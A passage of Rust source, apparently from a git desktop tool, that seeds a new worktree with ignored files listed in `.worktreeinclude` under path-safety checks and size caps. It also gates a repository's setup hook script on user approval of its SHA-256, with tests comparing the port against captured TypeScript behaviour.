//! Preparing a fresh worktree (was the seeding and the hook lookup of `src/main/local/git/worktree-seed.ts`).
//!
//! `seed` copies what the main checkout's `.worktreeinclude` names into the worktree `worktree add` just made: one
//! path or glob per line (`#` comments; `*`, `?`, `**`), relative to the main checkout. A match is copied only when
//! git ignores it there (`check-ignore`, which never reports a tracked file), so a tracked file is never copied over
//! the checkout git made; a folder's entries are each asked again. Absolute paths, `..`, `.git` and `!` negations are
//! refused; a match whose real path leaves the main checkout is refused, and a link is recreated only when it points
//! inside it. At most `SEED_MAX_FILES` files, and `SEED_MAX_BYTES` bytes unless the volume clones (every file is
//! first asked as a clone; from the first one the volume refuses, the byte cap counts what takes real disk); what
//! does not fit, or is not reached within the time main allows, is skipped with a note. A file the worktree already
//! has is never overwritten.
//!
//! The whole seed is one request under main's hold (`coreGit`): a cancelled one starts no git and makes no further
//! file call. It reads the main checkout and writes the worktree only: every call that creates, links or removes
//! takes a `Place`, which only `Worktree::place` makes, after it checked the path stays in the worktree. The file
//! calls and the entry check are disk care's (`disk/tree.rs`); a junction is this module's own need (`sys.rs`).
//!
//! `hook` finds the repository's script for a worktree hook and where its log goes; main runs the script itself
//! (`runWorktreeHook`), under the supervisor that ends a script's whole process tree.
//!
//! The setup hook runs only as the person approved it (W01, Orca's created-worktree setup trust): `hook` with
//! `trust` names the SHA-256 of the script's bytes and compares it with the approved ones of its repository, kept in
//! `<userData>/worktree-hook-approvals.json` (`trust_verdict`). A repository Momo has no record of starts with
//! nothing approved, so its main checkout's own script is asked about once too; content that differs from every
//! approved one is `ask` and does not run until the person says yes (`git.worktreeHookApprove`).
//! Only approvals are kept: a no leaves nothing behind, so the next create with that content asks again. The supervisor
//! hashes the script again right before it starts it (`supervise/hook.rs`), so what runs is what was compared.

use std::cmp::Ordering;
use std::collections::HashSet;
use std::fs;
use std::io;
use std::path::{MAIN_SEPARATOR, Path, PathBuf};
use std::time::{Duration, Instant};

use serde::{Deserialize, Serialize};
use tokio::runtime::Handle;

use super::orphans::inside;
use super::read::{self, blocking};
use super::run::Git;
use super::worktree::real;
use crate::disk::tree;
use crate::fs::error::Codes;
use crate::fs::order::js_trim;
use crate::server::{Fault, Scope};

const INCLUDE_FILE: &str = ".worktreeinclude";
pub(super) const SEED_MAX_BYTES: u64 = 50 * 1024 * 1024;
const SEED_MAX_FILES: u32 = 10_000;
const MAX_INCLUDE_BYTES: u64 = 64 * 1024;
const MAX_PATTERNS: usize = 200;
/// Paths one `check-ignore` is asked about.
const CHECK_IGNORE_PATHS: usize = 100;

/// One line of `.worktreeinclude`: a pattern, or why it is refused.
#[derive(Debug, PartialEq)]
enum Line {
    Pattern(String),
    Refused(&'static str),
}

/// `includePattern`: none for a blank line or a comment.
fn include_pattern(line: &str) -> Option<Line> {
    let text = js_trim(line);
    if text.is_empty() || text.starts_with('#') {
        return None;
    }
    if text.starts_with('!') {
        return Some(Line::Refused("negation"));
    }
    let slashed = text.replace('\\', "/");
    let pattern = slashed.trim_end_matches('/');
    let drive = matches!(pattern.as_bytes(), [letter, b':', ..] if letter.is_ascii_alphabetic());
    if pattern.is_empty() || pattern.starts_with('/') || drive {
        return Some(Line::Refused("absolute"));
    }
    if pattern
        .split('/')
        .any(|part| matches!(part, ".." | "." | ""))
    {
        return Some(Line::Refused("outside"));
    }
    if pattern.split('/').any(|part| part == ".git") {
        return Some(Line::Refused("git"));
    }
    Some(Line::Pattern(pattern.to_owned()))
}

/// One step of a glob, over UTF-16 units as the TypeScript's regular expression read them.
enum Step {
    Unit(u16),
    /// `?`: one unit that is not `/`.
    One,
    /// `*`: units that are not `/`.
    Run,
    /// `**`: any units of one line (the expression's `.` matched no line end).
    Deep,
    /// `**/`: nothing, or any units of one line and a `/`.
    DeepSlash,
}

const SLASH: u16 = b'/' as u16;

fn is_glob(pattern: &str) -> bool {
    pattern.contains(['*', '?'])
}

/// `globRegex`: `*`, `?` and `**`; every other character stands for itself.
fn glob(pattern: &str) -> Vec<Step> {
    const STAR: u16 = b'*' as u16;
    let units: Vec<u16> = pattern.encode_utf16().collect();
    let mut steps = Vec::with_capacity(units.len());
    let mut at = 0;
    while at < units.len() {
        let unit = units[at];
        at += 1;
        steps.push(if unit == STAR && units.get(at) == Some(&STAR) {
            at += 1;
            if units.get(at) == Some(&SLASH) {
                at += 1;
                Step::DeepSlash
            } else {
                Step::Deep
            }
        } else if unit == STAR {
            Step::Run
        } else if unit == u16::from(b'?') {
            Step::One
        } else {
            Step::Unit(unit)
        });
    }
    steps
}

/// What ends a line for a regular expression's `.`.
fn ends_line(unit: u16) -> bool {
    matches!(unit, 0x0a | 0x0d | 0x2028 | 0x2029)
}

/// `at[p]` says the steps so far can end before unit `p`; this extends every such end over units `through` allows.
fn extend(at: &mut [bool], path: &[u16], through: impl Fn(u16) -> bool) {
    for (position, unit) in path.iter().enumerate() {
        if at[position] && through(*unit) {
            at[position + 1] = true;
        }
    }
}

/// Whether the whole of `path` matches the glob (`^…$`).
fn glob_matches(steps: &[Step], path: &str) -> bool {
    let path: Vec<u16> = path.encode_utf16().collect();
    let mut at = vec![false; path.len() + 1];
    at[0] = true;
    for step in steps {
        let mut next = vec![false; path.len() + 1];
        match step {
            Step::Unit(_) | Step::One => {
                for (position, &unit) in path.iter().enumerate() {
                    let fits = match step {
                        Step::Unit(wanted) => unit == *wanted,
                        _ => unit != SLASH,
                    };
                    next[position + 1] = at[position] && fits;
                }
            }
            Step::Run => {
                next.copy_from_slice(&at);
                extend(&mut next, &path, |unit| unit != SLASH);
            }
            Step::Deep => {
                next.copy_from_slice(&at);
                extend(&mut next, &path, |unit| !ends_line(unit));
            }
            Step::DeepSlash => {
                let mut deep = at.clone();
                extend(&mut deep, &path, |unit| !ends_line(unit));
                next.copy_from_slice(&at);
                for (position, &unit) in path.iter().enumerate() {
                    if deep[position] && unit == SLASH {
                        next[position + 1] = true;
                    }
                }
            }
        }
        at = next;
    }
    at[path.len()]
}

/// The order of JavaScript's default `sort`: by UTF-16 units.
fn js_order(a: &str, b: &str) -> Ordering {
    a.encode_utf16().cmp(b.encode_utf16())
}

/// `path.join(folder, name)` for an entry of a relative folder: the platform's separators.
fn entry_of(folder: &str, name: &str) -> String {
    let folder = if cfg!(windows) {
        folder.replace('/', "\\")
    } else {
        folder.to_owned()
    };
    format!("{folder}{MAIN_SEPARATOR}{name}")
}

/// The worktree a seed fills: the one folder it creates anything in. `real` is its real path.
struct Worktree {
    real: String,
}

/// A path in the worktree that a seed may create. Only `Worktree::place` makes one, and every call that creates,
/// links or removes takes one, so nothing is written where `place` did not look.
struct Place(PathBuf);

impl Worktree {
    /// Where `relative` goes in the worktree, when that is in it: it is a path inside (`tree::relative_entries`: no
    /// `..`, not absolute, on Windows no `:`, which is a drive or a file's stream), no part of it is one Windows reads
    /// as another name (a `.` or a space at a part's end is dropped there, so `secret.` would be the file `secret`),
    /// its nearest folder that exists is a folder (a folder the branch checked out as a link would carry the write
    /// away) and that folder's real path is the worktree or inside it (`destinationInside`).
    fn place(&self, relative: &str) -> Option<Place> {
        let renamed = cfg!(windows)
            && relative
                .split(['/', '\\'])
                .any(|part| part.ends_with(['.', ' ']));
        if renamed || tree::relative_entries([relative]).is_err() {
            return None;
        }
        let to = tree::under(&self.real, relative);
        let top = Path::new(&self.real);
        let mut dir = to.parent()?;
        while dir != top && dir.starts_with(top) {
            match fs::symlink_metadata(dir) {
                Ok(meta) if meta.is_dir() => break,
                Ok(_) => return None,
                Err(_) => dir = dir.parent()?,
            }
        }
        let resolved = real(&dir.to_string_lossy()).ok()?;
        (resolved == self.real || inside(&self.real, &resolved)).then_some(Place(to))
    }

    /// `path.join(worktree, path.relative(checkout, inside))`: where the main checkout's `inside` is in the worktree.
    fn mirror(&self, checkout: &str, inside: &str) -> PathBuf {
        let depth = Path::new(checkout).components().count();
        let mut path = PathBuf::from(&self.real);
        path.extend(Path::new(inside).components().skip(depth));
        path
    }
}

impl Place {
    fn path(&self) -> &Path {
        &self.0
    }

    /// `mkdir(path.dirname(to), { recursive: true })`.
    fn make_parent(&self) -> Result<(), Fault> {
        self.0
            .parent()
            .map_or(Ok(()), |parent| tree::make_dirs(parent, 0o777))
    }

    /// `copyFile(from, to)`: the file's bytes and mode.
    fn copy(&self, from: &Path) -> Result<(), Fault> {
        tree::copy(from, &self.0)
    }

    /// A link with the text `text`, as it was read.
    #[cfg(not(windows))]
    fn link(&self, text: &Path) -> Result<(), Fault> {
        tree::symlink(text, &self.0)
    }

    /// A junction to the folder `target`: it needs no privilege, where a symlink needs Developer Mode or an
    /// administrator (pnpm's `node_modules` are junctions).
    #[cfg(windows)]
    fn link(&self, target: &Path) -> Result<(), Fault> {
        crate::sys::junction(target, &self.0).map_err(|error| {
            crate::fs::error::NodeError::with_dest(
                &error,
                "symlink",
                Some(&target.to_string_lossy()),
                Some(&self.0.to_string_lossy()),
            )
            .fault(Codes::None)
        })
    }

    /// `rm(to, { force: true })` of a link this seed made: the link itself, never what it names.
    fn unlink(&self, scope: &Scope) -> Result<(), Fault> {
        tree::remove(&self.0, false, scope)
    }
}

/// Makes `to` a clone of the file `from` or fails leaving no file: what `copyFile` with `COPYFILE_FICLONE_FORCE` was.
type Cloner = Box<dyn FnMut(&Path, &Place) -> io::Result<()> + Send>;

/// The volume's own clone: APFS `clonefile` (was `/bin/cp -c`, one process a file) and Linux's reflink (Btrfs, XFS).
/// Windows has none here, as libuv had none (`ENOSYS`).
fn volume_cloner() -> Cloner {
    Box::new(|from, to| {
        #[cfg(any(target_os = "macos", target_os = "linux"))]
        return crate::sys::clone_file(from, to.path());
        #[cfg(not(any(target_os = "macos", target_os = "linux")))]
        {
            let _ = (from, to);
            Err(io::ErrorKind::Unsupported.into())
        }
    })
}

/// A test's stand-in for a volume: the first `clones` files count as cloned (each a plain copy), every later one is
/// refused as a volume without reflinks refuses it.
fn pretend_cloner(mut clones: u32) -> Cloner {
    Box::new(move |from, to| {
        if clones == 0 {
            return Err(io::ErrorKind::Unsupported.into());
        }
        clones -= 1;
        fs::copy(from, to.path()).map(drop)
    })
}

#[derive(Serialize, Debug, PartialEq)]
pub struct Skipped {
    path: String,
    reason: String,
}

/// `WorktreeSeedReport`: `cloned` only when every file was a clone.
#[derive(Serialize, Debug)]
pub struct Report {
    copied: u32,
    bytes: u64,
    cloned: bool,
    skipped: Vec<Skipped>,
}

/// One seed under way.
struct Seed<'a> {
    git: &'a Git,
    gits: &'a Handle,
    scope: &'a Scope,
    /// The main checkout's real path.
    root: String,
    worktree: Worktree,
    cloner: Cloner,
    /// Whether the volume clones: unknown until the first file was tried.
    clone: Option<bool>,
    files: u32,
    bytes: u64,
    /// Bytes that took real disk (a clone takes none): what `SEED_MAX_BYTES` bounds.
    disk: u64,
    skipped: Vec<Skipped>,
    full: bool,
    /// Links made with an absolute target in the main checkout, and where that target is in the worktree.
    absolute: Vec<(Place, PathBuf)>,
    deadline: Instant,
}

impl Seed<'_> {
    /// Before every git and every file call: a cancelled request does no more.
    fn live(&self) -> Result<(), Fault> {
        tree::live(self.scope)
    }

    fn skip(&mut self, path: &str, reason: &str) {
        self.skipped.push(Skipped {
            path: path.to_owned(),
            reason: reason.to_owned(),
        });
    }

    /// The paths git ignores among `paths` (relative to the main checkout), named with `/` as git prints them; a
    /// tracked file is never among them. A `\` in an argument would come back quoted on Windows.
    fn ignored_among(&self, paths: &[String]) -> Result<HashSet<String>, Fault> {
        let mut ignored = HashSet::new();
        for chunk in paths.chunks(CHECK_IGNORE_PATHS) {
            self.live()?;
            let slashed: Vec<String> = chunk.iter().map(|path| path.replace('\\', "/")).collect();
            let mut args = vec!["check-ignore", "--"];
            args.extend(slashed.iter().map(String::as_str));
            let output = self.gits.block_on(self.git.raw(&self.root, &args))?;
            if output.code > 1 {
                continue;
            }
            for item in output.text().split('\n').filter(|item| !item.is_empty()) {
                ignored.insert(item.strip_suffix('/').unwrap_or(item).to_owned());
            }
        }
        Ok(ignored)
    }

    /// What the patterns name in the main checkout, in JavaScript's sort order: a plain path that exists, and for
    /// globs the ignored, untracked paths git lists (an ignored folder once, its contents not walked). Only a path
    /// inside the checkout is looked at (`tree::relative_entries`; on Windows a `:` part names a drive or a stream).
    fn candidates(&self, patterns: &[String]) -> Result<Vec<String>, Fault> {
        let within = |path: &str| tree::relative_entries([path]).is_ok();
        let mut found = HashSet::new();
        for pattern in patterns.iter().filter(|pattern| !is_glob(pattern)) {
            self.live()?;
            if within(pattern) && fs::symlink_metadata(tree::under(&self.root, pattern)).is_ok() {
                found.insert(pattern.clone());
            }
        }
        let globs: Vec<Vec<Step>> = patterns
            .iter()
            .filter(|pattern| is_glob(pattern))
            .map(|pattern| glob(pattern))
            .collect();
        if !globs.is_empty() {
            self.live()?;
            let args = [
                "ls-files",
                "-z",
                "--others",
                "--ignored",
                "--exclude-standard",
                "--directory",
            ];
            let listed = self.gits.block_on(self.git.raw(&self.root, &args))?;
            if listed.code == 0 {
                for raw in listed.text().split('\0') {
                    let item = raw.strip_suffix('/').unwrap_or(raw);
                    if within(item) && globs.iter().any(|steps| glob_matches(steps, item)) {
                        found.insert(item.to_owned());
                    }
                }
            }
        }
        let mut found: Vec<String> = found.into_iter().collect();
        found.sort_by(|a, b| js_order(a, b));
        Ok(found)
    }

    /// Copies `relative`, which the caller found ignored; a folder's entries are each asked again (a force-added file
    /// in an ignored folder is tracked).
    fn copy_entry(&mut self, relative: &str) -> Result<(), Fault> {
        self.live()?;
        if Instant::now() >= self.deadline {
            self.skip(relative, "budget");
            self.full = true;
            return Ok(());
        }
        let from = tree::under(&self.root, relative);
        let Ok(meta) = fs::symlink_metadata(&from) else {
            return Ok(());
        };
        let kind = meta.file_type();
        if kind.is_dir() {
            let listed = fs::read_dir(&from)
                .and_then(Iterator::collect::<io::Result<Vec<_>>>)
                .map_err(|error| tree::fault(&error, "scandir", &from))?;
            let mut names: Vec<String> = listed
                .iter()
                .map(|entry| entry.file_name().to_string_lossy().into_owned())
                .filter(|name| name != ".git")
                .collect();
            names.sort_by(|a, b| js_order(a, b));
            let entries: Vec<String> = names.iter().map(|name| entry_of(relative, name)).collect();
            let ignored = self.ignored_among(&entries)?;
            for entry in &entries {
                if !ignored.contains(&entry.replace('\\', "/")) {
                    self.skip(entry, "not_ignored");
                    continue;
                }
                self.copy_entry(entry)?;
                if self.full {
                    return Ok(());
                }
            }
            return Ok(());
        }
        if !kind.is_file() && !kind.is_symlink() {
            return Ok(());
        }
        self.live()?;
        if fs::symlink_metadata(tree::under(&self.worktree.real, relative)).is_ok() {
            self.skip(relative, "exists");
            return Ok(());
        }
        let Some(place) = self.worktree.place(relative) else {
            self.skip(relative, "destination_outside");
            return Ok(());
        };
        if kind.is_symlink() {
            let resolved = real(&from.to_string_lossy()).ok();
            let Some(resolved) = resolved.filter(|resolved| inside(&self.root, resolved)) else {
                self.skip(relative, "symlink_outside");
                return Ok(());
            };
            // A file link on Windows is copied: a symlink there needs Developer Mode or an administrator.
            let recreated = !cfg!(windows) || fs::metadata(&from).is_ok_and(|meta| meta.is_dir());
            if recreated {
                self.live()?;
                place.make_parent()?;
                let text = tree::read_link(&from)?.to_string_lossy().into_owned();
                #[cfg(windows)]
                let target = {
                    let parent = place.path().parent().unwrap_or(Path::new(""));
                    read::resolve(&parent.to_string_lossy(), &text)
                };
                #[cfg(not(windows))]
                let target = &text;
                place.link(Path::new(&target))?;
                if read::is_absolute(&text) {
                    let mirrored = self.worktree.mirror(&self.root, &resolved);
                    self.absolute.push((place, mirrored));
                }
                return Ok(());
            }
        }
        // A link's size is its text's, as libuv's `lstat` gave it.
        let size = tree::entry_size(&from, &meta)?;
        if self.files + 1 > SEED_MAX_FILES
            || (self.clone == Some(false) && self.disk + size > SEED_MAX_BYTES)
        {
            self.skip(relative, "budget");
            self.full = true;
            return Ok(());
        }
        self.live()?;
        place.make_parent()?;
        if self.clone != Some(false) {
            // Every file of a cloning seed is a clone: a plain copy would take real disk past the byte budget, which
            // cloning switched off. A refused clone leaves no file, so the plain copy below starts clean.
            if (self.cloner)(&from, &place).is_ok() {
                self.clone = Some(true);
                self.files += 1;
                self.bytes += size;
                return Ok(());
            }
            // The bytes cloned so far took no disk: the byte budget starts here.
            self.clone = Some(false);
            if size > SEED_MAX_BYTES {
                self.skip(relative, "budget");
                self.full = true;
                return Ok(());
            }
            self.live()?;
        }
        place.copy(&from)?;
        self.files += 1;
        self.bytes += size;
        self.disk += size;
        Ok(())
    }

    /// A link written with an absolute path into the main checkout points at the worktree's own copy once there is
    /// one (a tracked file, or one this seed copied): the worktree's edits then reach what it links to, never the main
    /// checkout's file. A target the worktree has no copy of keeps the main checkout's (a shared store).
    fn point_links_at_worktree(&mut self) -> Result<(), Fault> {
        for (place, mirrored) in std::mem::take(&mut self.absolute) {
            self.live()?;
            if fs::symlink_metadata(&mirrored).is_err() {
                continue;
            }
            place.unlink(self.scope)?;
            #[cfg(windows)]
            place.link(&mirrored)?;
            #[cfg(not(windows))]
            {
                let parent = place.path().parent().unwrap_or(Path::new("/"));
                place.link(&relative(parent, &mirrored))?;
            }
        }
        Ok(())
    }
}

/// `path.relative(from, to)` for two absolute, resolved paths.
#[cfg(not(windows))]
fn relative(from: &Path, to: &Path) -> PathBuf {
    let shared = from
        .components()
        .zip(to.components())
        .take_while(|(a, b)| a == b)
        .count();
    let mut path = PathBuf::new();
    for _ in from.components().skip(shared) {
        path.push("..");
    }
    path.extend(to.components().skip(shared));
    path
}

/// What a seed may take beyond the paths: `budget` is how long it may start new entries, `pretend_clones` a test's
/// stand-in for the volume (`pretend_cloner`).
pub struct Limits {
    pub budget: Duration,
    pub pretend_clones: Option<u32>,
}

/// Copies the main checkout's `.worktreeinclude` matches into the worktree at `target`; none when the repository has
/// no such file.
pub async fn seed(
    git: Git,
    scope: Scope,
    primary: String,
    target: String,
    limits: Limits,
) -> Result<Option<Report>, Fault> {
    let cloner = limits
        .pretend_clones
        .map_or_else(volume_cloner, pretend_cloner);
    seed_cloning(git, scope, primary, target, limits.budget, cloner).await
}

/// `seed` with the way a file is cloned.
async fn seed_cloning(
    git: Git,
    scope: Scope,
    primary: String,
    target: String,
    budget: Duration,
    cloner: Cloner,
) -> Result<Option<Report>, Fault> {
    let gits = Handle::current();
    // The walk is file calls with a git between them: it runs whole on the blocking pool and waits for each git there.
    blocking(move || run(&git, &gits, &scope, &primary, &target, budget, cloner)).await?
}

fn run(
    git: &Git,
    gits: &Handle,
    scope: &Scope,
    primary: &str,
    target: &str,
    budget: Duration,
    cloner: Cloner,
) -> Result<Option<Report>, Fault> {
    if scope.cancelled() {
        return Err(Fault::cancelled());
    }
    let root = real(primary).map_err(|error| error.fault(Codes::None))?;
    let list_file = tree::under(&root, INCLUDE_FILE);
    let Some(list) = fs::metadata(&list_file).ok().filter(fs::Metadata::is_file) else {
        return Ok(None);
    };
    let worktree = Worktree {
        real: real(target).map_err(|error| error.fault(Codes::None))?,
    };
    let mut seed = Seed {
        git,
        gits,
        scope,
        root,
        worktree,
        cloner,
        clone: None,
        files: 0,
        bytes: 0,
        disk: 0,
        skipped: Vec::new(),
        full: false,
        absolute: Vec::new(),
        deadline: Instant::now() + budget,
    };
    if list.len() > MAX_INCLUDE_BYTES {
        seed.skip(INCLUDE_FILE, "too_large");
        return Ok(Some(seed.report()));
    }
    let text = fs::read(&list_file).map_err(|error| tree::fault(&error, "open", &list_file))?;
    let mut patterns = Vec::new();
    for line in String::from_utf8_lossy(&text).split('\n') {
        match include_pattern(line) {
            Some(Line::Refused(reason)) => seed.skip(js_trim(line), reason),
            Some(Line::Pattern(pattern)) if patterns.len() < MAX_PATTERNS => patterns.push(pattern),
            // Past `MAX_PATTERNS` a pattern is dropped without a note, as a blank line is.
            Some(Line::Pattern(_)) | None => {}
        }
    }
    // A parent folder that is a link would carry the copy out of the checkout (and git refuses such a path).
    let mut found = Vec::new();
    for candidate in seed.candidates(&patterns)? {
        seed.live()?;
        let parent = tree::under(&seed.root, &candidate);
        let parent = parent.parent().map(Path::to_string_lossy);
        let resolved = parent.and_then(|parent| real(&parent).ok());
        if resolved.is_some_and(|parent| parent == seed.root || inside(&seed.root, &parent)) {
            found.push(candidate);
        } else {
            seed.skip(&candidate, "symlink_outside");
        }
    }
    let ignored = seed.ignored_among(&found)?;
    for candidate in &found {
        seed.live()?;
        // git never reports a folder that holds a tracked file as ignored; `copy_entry` asks about each entry instead.
        let folder = fs::symlink_metadata(tree::under(&seed.root, candidate))
            .is_ok_and(|meta| meta.is_dir());
        if !folder && !ignored.contains(candidate) {
            seed.skip(candidate, "not_ignored");
        } else if seed.full {
            seed.skip(candidate, "budget");
        } else if let Err(failure) = seed.copy_entry(candidate) {
            if scope.cancelled() {
                return Err(Fault::cancelled());
            }
            seed.skip(candidate, &failure.message);
        }
    }
    seed.point_links_at_worktree()?;
    Ok(Some(seed.report()))
}

impl Seed<'_> {
    fn report(self) -> Report {
        Report {
            copied: self.files,
            bytes: self.bytes,
            cloned: self.clone == Some(true),
            skipped: self.skipped,
        }
    }
}

/// A worktree hook's script and where its log goes; with `trust`, the script's content id and the verdict on it.
#[derive(Serialize, Debug, PartialEq)]
#[serde(rename_all = "camelCase")]
pub struct Hook {
    script: String,
    log_path: String,
    #[serde(skip_serializing_if = "Option::is_none")]
    sha256: Option<String>,
    #[serde(skip_serializing_if = "Option::is_none")]
    trust: Option<Verdict>,
    #[serde(skip_serializing_if = "Option::is_none")]
    text: Option<String>,
}

/// Whether a setup hook's content may run.
#[derive(Serialize, Debug, PartialEq, Clone, Copy)]
#[serde(rename_all = "camelCase")]
pub enum Verdict {
    /// The person approved this content.
    Run,
    /// Content the person has not approved: it does not run, and they are asked.
    Ask,
}

/// Where the approvals are kept (`<userData>/worktree-hook-approvals.json`); `None`: this process's memory only.
#[derive(Deserialize, Default)]
pub struct TrustParams {
    pub file: Option<PathBuf>,
}

/// The most content ids kept per repository (the oldest go first). Repositories are never dropped.
const TRUST_KEEP: usize = 20;

#[derive(Serialize, Deserialize, Default, Clone, Debug, PartialEq)]
struct RepoTrust {
    #[serde(default)]
    approved: Vec<String>,
}

/// The approvals as read: the repositories Momo has seen (a repository seen with no setup hook has an empty list), or
/// `Unreadable` when the file exists but could not be read or parsed. Then nothing runs without the person's yes, and
/// the file is not written over until a yes is recorded.
#[derive(Clone, Debug)]
enum TrustFile {
    Read(std::collections::BTreeMap<String, RepoTrust>),
    Unreadable,
}

static TRUST: std::sync::LazyLock<
    std::sync::Mutex<std::collections::HashMap<Option<PathBuf>, TrustFile>>,
> = std::sync::LazyLock::new(Default::default);

fn load_trust(file: Option<&Path>) -> TrustFile {
    let Some(file) = file else {
        return TrustFile::Read(Default::default());
    };
    match fs::read(file) {
        Err(error) if error.kind() == io::ErrorKind::NotFound => {
            TrustFile::Read(Default::default())
        }
        Err(_) => TrustFile::Unreadable,
        Ok(bytes) => serde_json::from_slice(&bytes).map_or(TrustFile::Unreadable, TrustFile::Read),
    }
}

/// Runs `work` over the approvals; when it returns a changed record, that record is saved first and becomes the
/// process's only once the save succeeded, so a failed save leaves nothing recorded that is not on disk.
fn with_trust<T>(
    file: &Option<PathBuf>,
    work: impl FnOnce(&TrustFile) -> (T, Option<std::collections::BTreeMap<String, RepoTrust>>),
) -> Result<T, Fault> {
    let mut all = TRUST
        .lock()
        .unwrap_or_else(|poisoned| poisoned.into_inner());
    let record = all
        .entry(file.clone())
        .or_insert_with(|| load_trust(file.as_deref()));
    let (value, changed) = work(record);
    if let Some(next) = changed {
        if let Some(file) = file {
            let bytes = serde_json::to_vec(&next)
                .map_err(|error| Fault::new("internal", error.to_string()))?;
            crate::disk::saves::write_kept(file, &bytes, Some(0o600), 0o700)?;
        }
        *record = TrustFile::Read(next);
    }
    Ok(value)
}

/// The verdict on content `sha` of `primary`'s setup hook (`sha` None: no hook was found). Only content the person said
/// yes to runs: a repository seen for the first time is recorded with nothing approved, so even its main checkout's own
/// script is asked about once (the re-review of 1 Dec 2026, defect 22: a first sight is no approval). A record that is
/// damaged or gone therefore trusts nothing either, and a yes given over it trusts that one repository and content only
/// (defect 09).
fn trust_verdict(
    record: &TrustFile,
    primary: &str,
    sha: Option<&str>,
) -> (
    Verdict,
    Option<std::collections::BTreeMap<String, RepoTrust>>,
) {
    let TrustFile::Read(repos) = record else {
        return (Verdict::Ask, None);
    };
    let (approved, changed) = match repos.get(primary) {
        Some(trust) => (trust.approved.clone(), None),
        None => {
            let mut next = repos.clone();
            next.insert(primary.to_owned(), RepoTrust::default());
            (Vec::new(), Some(next))
        }
    };
    let run = sha.is_some_and(|sha| approved.iter().any(|known| known == sha));
    (if run { Verdict::Run } else { Verdict::Ask }, changed)
}

/// Records the person's yes to content `sha` of `primary`'s setup hook (over an unreadable file too: from then on
/// only what was said yes to since runs).
pub fn trust_approve(params: &TrustParams, primary: &str, sha: &str) -> Result<(), Fault> {
    if sha.len() != 64 || !sha.bytes().all(|byte| byte.is_ascii_hexdigit()) {
        return Err(Fault::new("invalid_request", "Not a script's content id"));
    }
    with_trust(&params.file, |record| {
        let mut next = match record {
            TrustFile::Read(repos) => repos.clone(),
            TrustFile::Unreadable => Default::default(),
        };
        let trust = next.entry(primary.to_owned()).or_default();
        trust.approved.retain(|known| known != sha);
        trust.approved.push(sha.to_owned());
        if trust.approved.len() > TRUST_KEEP {
            trust.approved.remove(0);
        }
        ((), Some(next))
    })
}

/// The most of a script the approval shows and records: one the person cannot read whole is never approved.
pub const REVIEW_MAX_BYTES: usize = 256 * 1024;

/// The SHA-256 of a script's bytes, as lowercase hex.
pub fn content_sha(bytes: &[u8]) -> String {
    crate::sha256_hex(bytes)
}

/// The repository's script `script` (`.momo/worktree-setup`, relative) for the worktree at `worktree`: its own
/// file before the main checkout's, none when neither has one. The log `log` goes in the worktree's git dir, in the
/// worktree itself when git names none.
pub async fn hook(
    git: &Git,
    primary: &str,
    worktree: &str,
    script: &str,
    log: &str,
    trust: Option<&TrustParams>,
) -> Result<Option<Hook>, Fault> {
    let candidates = [worktree, primary].map(|dir| tree::under(&read::native(dir), script));
    let found = candidates
        .iter()
        .find(|file| fs::metadata(file).is_ok_and(|meta| meta.is_file()))
        .cloned();
    let Some(script) = found else {
        // Seen without a hook: recorded, and a hook that appears later is asked about like any other.
        if let Some(params) = trust {
            with_trust(&params.file, |record| trust_verdict(record, primary, None))?;
        }
        return Ok(None);
    };
    let (sha256, verdict, text) = match trust {
        None => (None, None, None),
        Some(params) => {
            // One read: the id, the verdict and the text the person is shown all come from the same bytes.
            let bytes = fs::read(&script).map_err(|error| Fault::new("io", error.to_string()))?;
            let sha = content_sha(&bytes);
            let verdict = with_trust(&params.file, |record| {
                trust_verdict(record, primary, Some(&sha))
            })?;
            // A NUL ends the text Windows' dialog shows: what follows it would be approved unseen (defect 23).
            let text = (bytes.len() <= REVIEW_MAX_BYTES && !bytes.contains(&0))
                .then(|| String::from_utf8(bytes).ok())
                .flatten();
            (Some(sha), Some(verdict), text)
        }
    };
    let git_dir = git
        .raw(worktree, &["rev-parse", "--absolute-git-dir"])
        .await?;
    let out = git_dir.text();
    let log_dir = if git_dir.code == 0 {
        js_trim(&out)
    } else {
        worktree
    };
    let log_path = tree::under(&read::native(log_dir), log);
    Ok(Some(Hook {
        script: script.to_string_lossy().into_owned(),
        log_path: log_path.to_string_lossy().into_owned(),
        sha256,
        trust: verdict,
        // Only for a script the person is asked about: the whole text, or none when it is not text or too long to
        // read, and then it cannot be approved.
        text: (verdict == Some(Verdict::Ask)).then_some(text).flatten(),
    }))
}

#[cfg(test)]
mod tests {
    use std::collections::BTreeMap;

    use serde_json::{Value, json};

    use super::*;
    use crate::git::run::tests::{git, runner};
    use crate::git::scm::tests::{repo_at, sh};

    /// What the TypeScript answered for the same inputs, before it was deleted.
    fn captured(table: &str) -> Vec<Value> {
        let rows: Value = serde_json::from_str(include_str!("seed-captured.json")).unwrap();
        rows[table].as_array().unwrap().clone()
    }

    #[test]
    fn reads_a_line_as_the_typescript_did() {
        let rows = captured("includePattern");
        assert_eq!(rows.len(), 97);
        for row in rows {
            let line = row[0].as_str().unwrap();
            let read = match include_pattern(line) {
                None => Value::Null,
                Some(Line::Pattern(pattern)) => json!({ "pattern": pattern }),
                Some(Line::Refused(reason)) => json!({ "refused": reason }),
            };
            assert_eq!(read, row[1], "{line:?}");
        }
    }

    #[test]
    fn matches_a_glob_as_the_typescript_s_regular_expression_did() {
        let paths: Vec<Value> = captured("globPaths");
        let rows = captured("glob");
        assert_eq!(rows.len() * paths.len(), 3496);
        for row in rows {
            let pattern = row[0].as_str().unwrap();
            let steps = glob(pattern);
            let matched: Vec<&Value> = paths
                .iter()
                .filter(|path| glob_matches(&steps, path.as_str().unwrap()))
                .collect();
            assert_eq!(json!(matched), row[1], "{pattern:?}");
        }
    }

    #[test]
    fn sorts_as_javascript_s_default_sort_did() {
        for row in captured("sort") {
            let mut names: Vec<&str> = row[0]
                .as_array()
                .unwrap()
                .iter()
                .map(|name| name.as_str().unwrap())
                .collect();
            names.sort_by(|a, b| js_order(a, b));
            assert_eq!(json!(names), row[1]);
        }
    }

    #[test]
    fn names_a_folder_s_entry_as_node_s_path_join_did() {
        let entry = if cfg!(windows) { r"a\b\c" } else { "a/b/c" };
        assert_eq!(entry_of("a/b", "c"), entry);
    }

    #[cfg(not(windows))]
    #[test]
    fn spells_a_relative_link_as_node_s_path_relative_did() {
        for (from, to, spelled) in [
            ("/w", "/w/conf", "conf"),
            ("/w/sub", "/w/conf", "../conf"),
            ("/w/a/b", "/w/c/d", "../../c/d"),
            ("/w/a", "/w/a", ""),
        ] {
            assert_eq!(relative(Path::new(from), Path::new(to)), Path::new(spelled));
        }
    }

